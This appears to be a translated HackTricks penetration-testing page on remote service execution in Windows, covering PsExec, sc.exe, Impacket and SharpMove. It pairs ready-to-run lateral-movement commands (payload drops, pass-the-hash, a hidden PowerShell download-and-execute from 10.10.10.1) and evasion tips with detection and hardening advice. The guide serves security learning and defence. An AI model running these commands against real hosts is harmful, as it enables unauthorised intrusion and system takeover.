# <span class="translation-source-anchor" id="remote-service-execution-psexec-winexec-scexec-smbexec-scmexec"></span>远程服务执行（PsExec、WinExec、ScExec、SMBExec、SCMExec）

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-do-they-work"></span>它们如何运作

这些技术通过 SMB/RPC 远程滥用 Windows 服务控制管理器（SCM），在目标主机上执行命令。服务控制管理器远程协议（SCMR）是一个基于 RPC 的接口，用于在远程计算机上配置和控制 Windows 服务。拥有足够权限时，操作人员可以创建或重新配置服务，使其二进制文件路径包含一条命令，然后启动该服务以远程执行命令。<sup>[[5]](#references)</sup>常见流程如下：

1. 通过 SMB/RPC（TCP/445）向目标进行身份验证；如果所用变体需要在此暂存文件或检索输出，则访问 ADMIN$ 共享。
2. 复制可执行文件，或指定服务将运行的 LOLBAS 命令行。
3. 通过 SCM（MS-SCMR over \PIPE\svcctl）远程创建服务，并将其指向相应命令或二进制文件。
4. 启动服务以执行有效载荷，并可选择通过命名管道捕获标准输入/标准输出。
5. 停止服务并进行清理（删除服务和任何已放置的二进制文件）。

Requirements/prereqs:
- 目标上的本地管理员（SeCreateServicePrivilege），或在目标上拥有明确的服务创建权限。
- 可访问 SMB（445），且主机防火墙允许远程服务管理；对于使用 ADMIN$ 暂存文件或检索输出的变体，ADMIN$ 必须可用。
- UAC 远程限制：使用本地账户时，令牌筛选可能会阻止管理员通过网络访问，除非使用内置 Administrator 账户或设置 LocalAccountTokenFilterPolicy=1。
- Kerberos 与 NTLM：使用主机名/FQDN 可启用 Kerberos；通过 IP 连接通常会回退到 NTLM（在安全强化环境中可能会被阻止）。

如果未指定服务账户，`CreateService` 会使用 `LocalSystem`，该账户拥有广泛的本地权限。这说明了成功执行 SCM 操作的重大影响。这不会自动禁用 UAC 或 Microsoft Defender：调用方仍需要远程 SCM 权限， 而且终端控制措施可以检查或阻止服务或有效载荷。<sup>[[7]](#references)</sup><sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="manual-scexecwinexec-via-scexe"></span>通过 sc.exe 手动使用 ScExec/WinExec

下面展示了一种最简的服务创建方法。服务映像可以是放置到目标上的 EXE，也可以是 cmd.exe 或 powershell.exe 之类的 LOLBAS。

```cmd
:: Execute a one-liner without dropping a binary
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\\Windows\\Temp\\o.txt" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc

:: Drop a payload to ADMIN$ and execute it (example path)
copy payload.exe \\TARGET\ADMIN$\Temp\payload.exe
sc.exe \\TARGET create HTSvc binPath= "C:\\Windows\\Temp\\payload.exe" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc
```

Notes:
- 启动非服务 EXE 时可能会遇到超时错误；但命令仍会执行。
- 若要更符合 OPSEC，优先使用无文件命令（cmd /c、powershell -enc），或删除已放置的文件。

在以下位置查找更详细的步骤：https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="tooling-and-examples"></span>工具与示例

### <span class="translation-source-anchor" id="sysinternals-psexecexe"></span>Sysinternals 的 PsExec.exe

- 经典管理工具，使用 SMB 将 PSEXESVC.exe 写入 ADMIN$，安装临时服务（默认名称为 PSEXESVC），并通过命名管道代理 I/O。
- 用法示例：<sup>[[1]](#references)</sup>

```cmd
:: Interactive SYSTEM shell on remote host
PsExec64.exe -accepteula \\HOST -s -i cmd.exe

:: Run a command as a specific domain user
PsExec64.exe -accepteula \\HOST -u DOMAIN\user -p 'Passw0rd!' cmd.exe /c whoami /all

:: Customize the service name for OPSEC (-r)
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

- 你可以通过 WebDAV 直接从 Sysinternals Live 启动：

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

操作安全（OPSEC）
- 会留下服务安装/卸载事件（除非使用 -r，否则服务名称通常为 PSEXESVC），并在执行期间创建 C:\Windows\PSEXESVC.exe。

### <span class="translation-source-anchor" id="impacket-psexecpy-psexec-like"></span>Impacket psexec.py（类似 PsExec）

- 使用内嵌的 RemCom 类服务。通过 ADMIN$ 写入一个临时服务二进制文件（通常使用随机名称），创建服务（默认通常为 RemComSvc），并通过命名管道代理 I/O。

```bash
# Password auth
psexec.py DOMAIN/user:Password@HOST cmd.exe

# Pass-the-Hash
psexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST cmd.exe

# Kerberos (use tickets in KRB5CCNAME)
psexec.py -k -no-pass -dc-ip 10.0.0.10 DOMAIN/user@host.domain.local cmd.exe

# Change service name and output encoding
psexec.py -service-name HTSvc -codec utf-8 DOMAIN/user:Password@HOST powershell -nop -w hidden -c "iwr http://10.10.10.1/a.ps1|iex"
```

在 Kali 上，Impacket 示例可能位于 `/usr/share/doc/python3-impacket/examples/`。如果未提供密码，工具会提示输入。Impacket 的 `-k` 会请求使用 Kerberos 而非 NTLM 进行身份验证，通常使用当前凭据缓存或提供的凭据。

```bash
#If no password is provided, it will be prompted
./psexec.py [[domain/]username[:password]@]<targetName or address>
./psexec.py -hashes <LM:NT> administrator@10.10.10.103 #Pass-the-Hash
psexec \\192.168.122.66 -u Administrator -p 123456Ww
psexec \\192.168.122.66 -u Administrator -p '<password>' # Sysinternals PsExec password authentication
```

痕迹
- C:\Windows\ 中的临时 EXE（随机 8 个字符）。除非另行指定，服务名称默认为 RemComSvc。

### <span class="translation-source-anchor" id="impacket-smbexecpy-smbexec"></span>Impacket smbexec.py（SMBExec）

- 创建一个临时服务来启动 cmd.exe，并使用命名管道进行 I/O。通常不会写入完整的 EXE 载荷；命令执行为半交互式。

```bash
smbexec.py DOMAIN/user:Password@HOST
smbexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral 和 SharpMove

- [SharpLateral](https://github.com/mertdas/SharpLateral)（C#）实现多种横向移动方法，包括基于服务的执行。

```cmd
SharpLateral.exe redexec HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe.exe malware.exe ServiceName
```

- [SharpMove](https://github.com/0xthirteen/SharpMove) 支持通过 SCM 进行经过身份验证的远程执行，以及通过其他几种 Windows 机制执行操作，包括修改/创建服务。

```cmd
SharpMove.exe action=modsvc computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true servicename=TestService
SharpMove.exe action=startservice computername=remote.host.local servicename=TestService
```

- 你还可以使用 CrackMapExec 通过不同后端（psexec/smbexec/wmiexec）执行：

```bash
cme smb HOST -u USER -p PASS -x "whoami" --exec-method psexec
cme smb HOST -u USER -H NTHASH -x "ipconfig /all" --exec-method smbexec
```

#### <span class="translation-source-anchor" id="scmexec-with-sharpmove"></span>使用 SharpMove 执行 SCM 操作

SCM 操作会创建名为 `WindowsDebug` 的服务，并将其指向远程主机上已存在的载荷。<sup>[[6]](#references)</sup>

```powershell
SharpMove.exe action=scm computername=remote.host.local command="C:\windows\temp\payload.exe" servicename=WindowsDebug amsi=true
```

## <span class="translation-source-anchor" id="opsec-detection-and-artifacts"></span>OPSEC、检测与痕迹

使用类似 PsExec 的技术时，主机/网络上常见的痕迹：
- 目标上会为所用管理员账户记录 Security 4624（登录类型 3）和 4672（特殊权限）事件。
- Security 5140/5145 文件共享和文件共享详细事件会显示对 ADMIN$ 的访问，以及服务二进制文件（例如 PSEXESVC.exe 或随机 8 字符 .exe 文件）的创建/写入。
- 目标上的 Service Control Manager 服务安装事件为 **System** 7045：服务名称可能为 PSEXESVC、RemComSvc 或自定义名称（`-r` / `-service-name`）。这可以证明服务已安装，但不能证明其映像已运行。将其时间戳和映像路径与进程事件或匹配的服务映像预取记录关联起来（如果有）。<sup>[[4]](#references)</sup>
- Sysmon 1（进程创建）：针对 services.exe 或服务映像；3（网络连接）；11（文件创建）：在 C:\Windows\ 中；17/18（管道创建/连接）：针对诸如 \\.\pipe\psexesvc、\\.\pipe\remcom_* 或随机生成的同类管道。
- Sysinternals EULA 注册表项：操作员主机上的 HKCU\Software\Sysinternals\PsExec\EulaAccepted=0x1（如果未被抑制）。

狩猎思路
- 针对 ImagePath 包含 cmd.exe /c、powershell.exe 或 TEMP 路径的服务安装发出警报。
- 检查 ParentImage 为 C:\Windows\PSEXESVC.exe 的进程创建事件，或检查 services.exe 的子进程是否以 LOCAL SYSTEM 身份运行并执行 shell。
- 标记以 -stdin/-stdout/-stderr 结尾的命名管道，或众所周知的 PsExec 克隆版管道名称。

## <span class="translation-source-anchor" id="troubleshooting-common-failures"></span>常见故障排除
- 创建服务时出现“拒绝访问”(5)：可能是未获得真正的本地管理员权限、本地帐户受到 UAC 远程限制，或 EDR 正在保护服务二进制文件路径免遭篡改。
- `The network path was not found (53)` 或无法连接到 ADMIN$：防火墙阻止了 SMB/RPC，或管理员共享已禁用。
- Kerberos 失败但 NTLM 被阻止：使用主机名/FQDN（而非 IP）连接，确保 SPN 配置正确；使用 Impacket 时，可通过票据提供 -k/-no-pass。
- 服务启动超时，但载荷已运行：如果使用的并非真正的服务二进制文件，这是预期现象；可将输出捕获到文件，或使用 smbexec 实时获取 I/O。

## <span class="translation-source-anchor" id="hardening-notes"></span>加固注意事项
- Windows 11 24H2 和 Windows Server 2025 默认要求出站 SMB 连接（以及 Windows 11 的入站连接）启用 SMB 签名。使用有效凭据时，这不会影响合法的 PsExec 使用，但会阻止未签名 SMB 中继攻击，并可能影响不支持签名的设备。<sup>[[2]](#references)</sup>
- 新的 SMB 客户端 NTLM 阻止功能（Windows 11 24H2/Server 2025）可能会在通过 IP 或连接到非 Kerberos 服务器时阻止回退到 NTLM。在经过加固的环境中，这会导致基于 NTLM 的 PsExec/SMBExec 无法使用；请使用 Kerberos（主机名/FQDN），或在确有需要时配置例外。<sup>[[2]](#references)</sup>
- 最小权限原则：尽量减少本地管理员成员，优先采用即时 (JIT)/恰好够用的管理员权限，强制使用 LAPS，并监控/警报服务安装事件 7045。

## <span class="translation-source-anchor" id="see-also"></span>另请参阅

- 基于 WMI 的远程执行（通常更少涉及文件）：

{{#ref}}
./wmiexec.md
{{#endref}}

- 基于 WinRM 的远程执行：

{{#ref}}
./winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [PsExec - Sysinternals | Microsoft Learn](https://learn.microsoft.com/sysinternals/downloads/psexec)
- [2] [Windows Server 2025 和 Windows 11 中的 SMB 安全加固](https://techcommunity.microsoft.com/blog/filecab/smb-security-hardening-in-windows-server-2025--windows-11/4226591)
- [3] [使用凭据控制 Windows 计算机——第 2 部分（PSExec 和服务）](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/)
- [4] [Microsoft – 使用系统事件日志排查意外重启问题](https://learn.microsoft.com/en-us/troubleshoot/windows-server/performance/troubleshoot-unexpected-reboots-system-event-logs)
- [5] [Microsoft 开放规范 - 服务控制管理器远程协议概述](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-scmr/d5bd5712-fa64-44bf-9433-3651f6a5ce97)
- [6] [GitHub - SharpMove](https://github.com/0xthirteen/SharpMove)
- [7] [Microsoft Learn - LocalSystem 帐户](https://learn.microsoft.com/en-us/windows/win32/services/localsystem-account)
- [8] [Microsoft Learn - `CreateService` 函数](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicea)

{{#include ../../banners/hacktricks-training.md}}
